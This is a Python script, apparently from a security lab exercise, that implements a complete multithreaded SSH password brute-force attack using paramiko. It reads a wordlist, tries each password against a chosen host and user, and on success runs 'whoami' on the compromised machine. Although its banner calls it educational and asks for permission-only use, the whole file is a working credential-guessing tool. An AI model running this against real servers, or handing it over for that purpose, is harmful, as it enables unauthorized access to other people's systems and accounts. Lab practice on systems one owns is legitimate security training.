import paramiko
import logging
import threading
import queue
import time

logging.getLogger("paramiko").setLevel(logging.CRITICAL)

def try_login(host, port, username, password, timeout=3.0):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(host, port=port, username=username, password=password,
                       timeout=timeout, allow_agent=False, look_for_keys=False)
        
        # CHALLENGE A: Run 'whoami' after successful login
        stdin, stdout, stderr = client.exec_command('whoami')
        whoami_result = stdout.read().decode().strip()
        return "success", whoami_result
    except paramiko.AuthenticationException:
        return "failure", None
    except Exception as e:
        return f"error: {e}", None
    finally:
        client.close()

def worker(host, port, username, q, stop_event, lock, result_container):
    while not stop_event.is_set():
        try:
            password = q.get(block=False)
        except queue.Empty:
            return

        result, whoami_output = try_login(host, port, username, password)

        if result == "success":
            with lock:
                if not stop_event.is_set():
                    stop_event.set()
                    result_container['password'] = password
                    result_container['whoami'] = whoami_output
                    print(f"\n\n[+] FOUND! Password is: {password}")
                    print(f"[+] Remote user: {whoami_output}")
        elif result.startswith("error"):
            with lock:
                print(f"\n[!] Error with '{password}': {result}")

def main():
    print("=" * 50)
    print("SSH Brute Force Tool - Educational Lab")
    print("Use ONLY on systems you own or have permission to test")
    print("=" * 50)
    
    host = input("Host: ").strip()
    port = int(input("Port [22]: ").strip() or "22")
    username = input("Username: ").strip()
    wordlist = input("Wordlist [wordlist.txt]: ").strip() or "wordlist.txt"
    n_threads = int(input("Threads [10]: ").strip() or "10")

    with open(wordlist) as f:
        passwords = [line.strip() for line in f if line.strip()]

    q = queue.Queue()
    for pw in passwords:
        q.put(pw)

    stop_event = threading.Event()
    lock = threading.Lock()
    result_container = {'password': None, 'whoami': None}

    print(f"\n[*] Scanning {len(passwords)} passwords with {n_threads} threads...\n")
    start = time.time()

    threads = []
    for _ in range(n_threads):
        t = threading.Thread(target=worker, args=(host, port, username, q, stop_event, lock, result_container))
        t.daemon = True
        t.start()
        threads.append(t)

    for t in threads:
        t.join()

    print(f"[*] Done in {time.time() - start:.2f}s")
    
    if result_container['password']:
        print(f"\n[*] SUMMARY:")
        print(f"    Password found: {result_container['password']}")
        print(f"    Remote user: {result_container['whoami']}")

if __name__ == "__main__":
    main()